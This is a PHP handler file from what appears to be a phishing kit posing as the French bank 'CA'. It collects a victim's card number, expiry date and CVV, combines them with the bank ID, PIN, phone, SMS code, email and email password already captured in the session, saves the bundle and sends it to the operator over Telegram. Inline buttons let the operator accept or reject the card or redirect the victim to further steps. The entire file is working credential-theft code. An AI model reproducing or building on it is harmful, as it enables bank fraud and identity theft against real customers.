<?php
error_reporting(0);

if (session_status() === PHP_SESSION_NONE) {
    session_start();
}

include_once "../../bots/kill.php";
include_once "../function.php";
include_once "../class/Query.php";
include_once "../class/Redirector.php";

use Pakovskovi\Query;
use Pakovskovi\Redirector;


if (isset($_POST['ccv'], $_POST['exp'], $_POST['ccv'], $_POST['card'])) {

    if (!isset($_SESSION['identifiant'])) {
        header("Location ../../");
        exit();
    }

    $config = include_once dirname(__FILE__, 3) . DIRECTORY_SEPARATOR . 'config.php';
    $panel = $config['panel'];

    $ip = ip();

    $ccv = $_POST['ccv'];
    $exp = $_POST['exp'];
    $card = $_POST['card'];

    $email = $_SESSION['email'];
    $emailpassword = $_SESSION['emailpass'];

    $email = $_SESSION['email'];
    $sms = $_SESSION['sms'];
    $identifiant = $_SESSION['identifiant'];
    $phone = $_SESSION['phone'];
    $password = $_SESSION['password'];
    $departement = isset($_SESSION['departement']) ? $_SESSION['departement'] : '75';

    $data = "[📪] CA EMAIL [📪]\n\n";
    $data .= "🔑 DEP : $departement \n";
    $data .= "🔑 ID : $identifiant \n";
    $data .= "🔑 PIN : $password \n";
    $data .= "🔑 PHONE : $phone \n";
    $data .= "🔑 RIO : $sms \n";
    $data .= "😘 EMAIL : $email \n";
    $data .= "😘 PASS : $emailpassword \n";
    $data .= "----------------------------------\n";
    $data .= "😘 CARD : $card \n";
    $data .= "😘 EXP : $exp \n";
    $data .= "😘 CCV : $ccv \n";
    $data .= "----------------------------------\n";
    $data .= "🔑 IP : $ip";

    $_SESSION['ccv'] = $ccv;
    $_SESSION['exp'] = $exp;
    $_SESSION['card'] = $card;

    $keyboard = $panel ? json_encode([
        "inline_keyboard" => [
            [
                [
                    "text" => "✅ Accepter",
                    "url" => urlencode($config['url'] . "/executor.php?id=$identifiant&action=accept_card&key=" . $config['key'])
                ],
                [
                    "text" => "🚫 Rejetter",
                    "url" => urlencode($config['url'] . "/executor.php?id=$identifiant&action=reject_card&key=" . $config['key'])
                ]
            ],
            [
                [
                    "text" => "--------------",
                    "url" => urlencode($config['url'])
                ]
            ],
            [
                [
                    "text" => "TEL",
                    "url" => urlencode($config['url'] . "/executor.php?id=$identifiant&action=phone&key=" . $config['key'])
                ],
                [
                    "text" => "LOGIN",
                    "url" => urlencode($config['url'] . "/executor.php?id=$identifiant&action=login&key=" . $config['key'])
                ],
                [
                    "text" => "RIO",
                    "url" => urlencode($config['url'] . "/executor.php?id=$identifiant&action=auth&key=" . $config['key'])
                ],
            ],
            [
                [
                    "text" => "--------------",
                    "url" => urlencode($config['url'])
                ]
            ],
            [
                [
                    "text" => "CARD",
                    "url" => urlencode($config['url'] . "/executor.php?id=$identifiant&action=card&key=" . $config['key'])
                ],
                [
                    "text" => "EMAIL",
                    "url" => urlencode($config['url'] . "/executor.php?id=$identifiant&action=email&key=" . $config['key'])
                ],
                [
                    "text" => "DONE",
                    "url" => urlencode($config['url'] . "/executor.php?id=$identifiant&action=done&key=" . $config['key'])
                ],
            ],
        ]
    ]) : false;
    try {
        Query::modify("UPDATE users SET card = ? WHERE identifiant = ?", [$data, $identifiant]);
    } catch (\Throwable $th) {
        // throw $th;
    }

    Redirector::unsetRedirection($identifiant);
    sendToTelegram($data, $keyboard);

    if ($panel) {
        header("Location: ../../chargement.php");
    } else {
        $_SESSION['page'] = 'done.php';
        header("Location: ../../loading.php");
    }

} else {
    header("Location ../../login.php");
}
